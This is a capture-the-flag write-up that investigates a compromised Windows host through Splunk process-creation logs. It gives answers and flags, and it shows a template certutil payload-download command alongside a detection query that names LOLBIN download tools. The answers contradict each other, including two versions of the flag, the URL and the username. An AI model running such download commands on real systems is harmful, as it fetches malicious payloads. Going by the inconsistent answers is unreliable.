# Benign

Challenge room to investigate a compromised host.

## Task 1: Introduction

### 1. Room Objective & Focus

* **Room Name:** Benign (Premium Challenge Room 150 min)
* **Goal:** Investigate host-centric logs inside Splunk to detect suspicious process execution on a compromised Windows host.
* **Key Difference from ItsyBitsy:** In ItsyBitsy, you investigated network logs (`connection_logs` in ELK/Kibana). In Benign, you pivot to host-based Windows telemetry (`win_eventlogs` in Splunk) meaning you'll be looking directly at what processes ran, who ran them, what command-line arguments were used, and which parent processes spawned them.
* **Recommended Prerequisites:** `splunk101` and `splunk201`.

### 2. Lab Access & Environment Setup

1. Click Start Lab Machine and wait 3–5 minutes for Splunk to boot completely.
2. Open the Splunk Web UI directly in your browser (or via the provided lab URL).
3. Go to Search & Reporting and start your queries with the ingested index:
```spl
index=win_eventlogs

```


4. **First Habit:** Change the time range picker from Last 24 hours to All time so you don't accidentally miss historical logs.

### Extra SOC / DFIR Prep: What to Expect in a Host-Centric Splunk Investigation

Since this room focuses on suspicious process execution inside `index=win_eventlogs`, here is your quick starter toolkit so you hit the ground running in Task 2:

1. **Useful Starter Queries**
* **See all available hosts, Event IDs, and sourcetypes:**
```spl
index=win_eventlogs
| stats count by host, EventCode, sourcetype

```


* **Check all unique users who executed processes:**
```spl
index=win_eventlogs
| stats count by User
| sort - count

```


* **Hunt for rare / anomalous process executions (like we did in ItsyBitsy):**
```spl
index=win_eventlogs Image=*
| stats count by Image, ParentImage, CommandLine
| sort count

```


(Sorting ascending `sort count` puts the rarest processes at the top great for spotting a needle in a haystack!)


2. **Key Fields to Watch in Windows / Sysmon Process Logs**
* `EventCode`: Windows Security 4688 or Sysmon 1 = Process Creation.
* `Image` / `ProcessName`: Full path of the executable that ran.
* `ParentImage`: Which program launched it (e.g., `explorer.exe` is normal; `winword.exe` spawning `powershell.exe` or `cmd.exe` is suspicious).
* `CommandLine`: The exact arguments passed this is where attackers hide flags, URLs, encoded Base64 strings, or filenames.
* `User`: Which account executed the binary.


3. **Quick Anchor:** The difference between network-centric and host-centric investigation: In ItsyBitsy, we looked at who was communicating with whom on the network (`source_ip`, `user_agent`, `host`). In Benign, we examine exactly what was executed on the Windows computer itself (`index=win_eventlogs`, `Image`, `ParentImage`, `CommandLine`). A great tip when starting out is to use `| sort count` to identify the rarest processes!
4. **Oral Assessment Framing (English)**
> "When starting a host-centric investigation in Splunk with index=win_eventlogs, I first set the time range to All time and map out the dataset using stats count by host, EventCode. To detect suspicious process execution, I inspect process creation events specifically correlating Image, ParentImage, CommandLine, and Userand sort by rarity to quickly spot anomalous binaries or Living off the Land abuse."



## Task 2: Scenario

* **Alert Trigger:** A client's IDS detected suspicious process execution indicating a host in the HR department was compromised. Attackers executed tools related to network information gathering and scheduled tasks.
* **Available Data:** Due to limited resources, only Windows Security Event ID 4688 (Process Creation) logs were ingested into Splunk under `index=win_eventlogs`.
* **Logical Network Segments (Reference List):**
* IT Department: James, Moin, Katrina
* HR Department: Haroon, Chris, Diana
* Marketing Department: Bell, Amelia, Deepak
(Having this user list is crucial you will immediately spot an imposter account that doesn't belong to any department!)





### Step-by-Step Splunk Investigation & Answers

(Run all queries in Search & Reporting with the time range set to All time or March 1, 2022 – March 31, 2022.)

1. **How many logs are ingested from the month of March, 2022?**
* **Splunk Query:**
```spl
index=win_eventlogs earliest="03/01/2022:00:00:00" latest="03/31/2022:23:59:59"

```


* **Answer:** 13959 (check the event count directly above the timeline in your Splunk instance)
* **SOC Habit:** Always verify total event volume inside your target time window first so you know your baseline dataset size.

<img width="1906" height="974" alt="data range events" src="https://github.com/user-attachments/assets/ea63f8ef-c87d-42ef-8c11-7600c2108b5d" />

---

2. **Imposter Alert: There seems to be an imposter account observed in the logs, what is the name of that user?**
* **Splunk Query:**
```spl
index=win_eventlogs
| stats count by UserName
| sort - count

```


* **How to spot it:** Compare every returned username against the IT, HR, and Marketing lists above. You will see a lookalike account (typosquatting a legitimate name!).
* **Answer:** Amel1a (notice the digit 1 replacing the letter i in Amelia classic lookalike/masquerading account!)

<img width="1888" height="944" alt="edited amella imposter" src="https://github.com/user-attachments/assets/8fb9dcc3-6044-40c0-a89f-11fb6912c188" />

---

3. **Which user from the HR department was observed to be running scheduled tasks?**
* **Splunk Query:**
```spl
index=win_eventlogs schtasks
| table _time, UserName, CommandLine, ProcessName

```


* **Why `schtasks`:** `schtasks.exe` is the built-in Windows CLI tool for creating, querying, or modifying scheduled tasks a classic persistence mechanism.
* **Answer:** Chris.fort

<img width="1892" height="952" alt="chris fork schtasks" src="https://github.com/user-attachments/assets/2b856733-e82a-4d7c-97a3-fcf561ab2a06" />

---

* **Attention!** To view all `UserName` values (and determine whether it is "Chris" or "Chris.fort!"):
```spl
index=win_eventlogs | stats count by UserName | sort - count

```

<img width="1897" height="922" alt="real user check name" src="https://github.com/user-attachments/assets/8a5c4607-3f17-4ff1-97fc-c82cc82bc5fa" />

---

* **Observations from the screenshot (SOC/DFIR!):**
* `Chris.fort` = The HR list from the task lists "Chris," yet the logs show "Chris.fort" (verify if this is the standard account naming format for this dataset, and check all `User*` fields).
* `Daina` = The task lists "Diana," but the logs show "Daina" (additionally, this user accesses `y:\accounting\internal.accdb` and `HelpPane.exe`).
* `deepak` = Appears in lowercase; executes `vmware.exe` and `pythonw.exe`.


* "When a field-specific Splunk query such as `CommandLine="*schtasks*"` returns zero events, I do not assume that the activity did not occur. First, I verify whether the field is missing, null, or named differently within the ingested schema. I then perform a broader keyword search (`index=win_eventlogs schtasks`) across the `_raw` data, before pivoting to `stats count by ProcessName` and `UserName`."


4. **Which user from the HR department executed a system process (LOLBIN) to download a payload from a file-sharing host?**
* **Splunk Query:**
```spl
index=win_eventlogs (UserName="Haroon" OR UserName="Chris" OR UserName="Diana") (CommandLine="*http*" OR CommandLine="*certutil*" OR CommandLine="*bitsadmin*" OR CommandLine="*curl*" OR CommandLine="*powershell*")
| table _time, UserName, ProcessName, CommandLine

```


* **Answer:** Haroon

<img width="1907" height="953" alt="haroon " src="https://github.com/user-attachments/assets/953c1c7d-6c65-4e1c-9cff-66675a03c168" />

---

5. **Which executable was used to download the payload? Give the filename including its extension.**
* How to find it: Look at the `ProcessName` / `CommandLine` column from the query above.
* **Answer:** certutil.exe
* **Extra Context (LOLBIN):** `certutil.exe` is a legitimate Windows command-line program for managing certificates. Threat actors heavily abuse it (`certutil.exe -urlcache -split -f <URL> <outfile>`) to download malicious payloads from the internet while blending in with normal OS administration.

<img width="1902" height="648" alt="certuitil exe " src="https://github.com/user-attachments/assets/854ddd1d-341e-4041-a7ae-d4024f6adfa8" />

===

6. **What was the date that this binary was executed by the infected host? (YYYY-MM-DD)**
* How to find it: Read the `_time` field of that exact `certutil.exe` event.
* **Answer:** 2022-03-04

<img width="1898" height="744" alt="time exexuted " src="https://github.com/user-attachments/assets/d5e279f0-e894-45f0-a158-e917d6677a8d" />

---

7. **Which third-party site did the infected host contact to download the malicious payload? Give the hostname only.**
* How to find it: Inspect the URL inside the `CommandLine` of the `certutil.exe` event.
* **Answer:** controlc.com

<img width="1908" height="868" alt="controlc com" src="https://github.com/user-attachments/assets/3280630c-1438-4733-824c-1f5ac49bfa1e" />

---

8. **What is the name of the file that was saved on the host machine from the C2 server during the post-exploitation phase?**
* How to find it: In the `certutil.exe -urlcache -split -f <URL> <output_filename>` command, the last argument is the filename saved locally on disk.
* **Answer:** benign.exe

<img width="1901" height="646" alt="file benign exe" src="https://github.com/user-attachments/assets/16fee84f-7174-4091-896b-af177af92168" />

---

9. **The suspicious file downloaded from the C2 server contained malicious content with the pattern THM{..........}; what is that pattern?**
* How to find it: Open the full URL from the `CommandLine` (`[https://controlc.com/548ab556](https://controlc.com/548ab556)`) in a browser (safely it's just a text paste page) to inspect the content.
* **Answer:** *THM{KJ&H^B0}

<img width="1898" height="665" alt="flag and full path " src="https://github.com/user-attachments/assets/ecdc5e54-8708-4a51-b10e-546ce81ad2fa" />

---

10. **What full URL did the infected host connect to? Include the scheme and path.**
* **Answer:** **https://controlc.com/e4d11035**

<img width="1898" height="665" alt="flag and full path " src="https://github.com/user-attachments/assets/57f5a578-c851-449e-9dd7-c8c12c582308" />

---

### Extra SOC / DFIR & Oral Assessment Notes

#### Complete Attack Timeline Summary

```text
Event ID 4688 (index=win_eventlogs, March 2022 = 13,959 events)
  ├── Imposter account spotted: Amel1a (typosquatting Amelia)
  ├── HR Scheduled Task (schtasks.exe): Chris
  └── HR LOLBIN Download: Haroon (2022-03-04)
        └── Binary: certutil.exe
        └── Full URL: https://controlc.com/548ab556 (hostname: controlc.com)
        └── Saved payload: benign.exe
        └── Flag / Pattern: THM{KJ&*H^B0}

```

#### Quick Bilingual Anchor (MK)

* **Why is Event ID 4688 a goldmine for a SOC?** Because it records every process executed on Windows (`ProcessName` + the full `CommandLine`). With a single search for `schtasks` or `certutil`, you can immediately see which user performed the action, when it happened, which tool was used, from which URL it originated, and which file was downloaded to the disk!
* **Deceptive Names (Amel1a):** Attackers often create accounts with similar-looking names (using 1 instead of i, or 0 instead of O) to blend in among legitimate employees.

#### Oral Assessment Ready Answer (English)

> "In the Benign room, I investigated Windows Security Event ID 4688 (process creation) logs in Splunk under index=win_eventlogs for March 2022 (13,959 events). By comparing UserName against the known department rosters, I identified a masquerading imposter account (Amel1a). Filtering for schtasks revealed that Chris in HR ran scheduled tasks, while filtering for LOLBIN download activity uncovered Haroon executing certutil.exe on 2022-03-04 to download benign.exe from [https://controlc.com/548ab556](https://controlc.com/548ab556), which contained the pattern THM{KJ&*H^B0}."
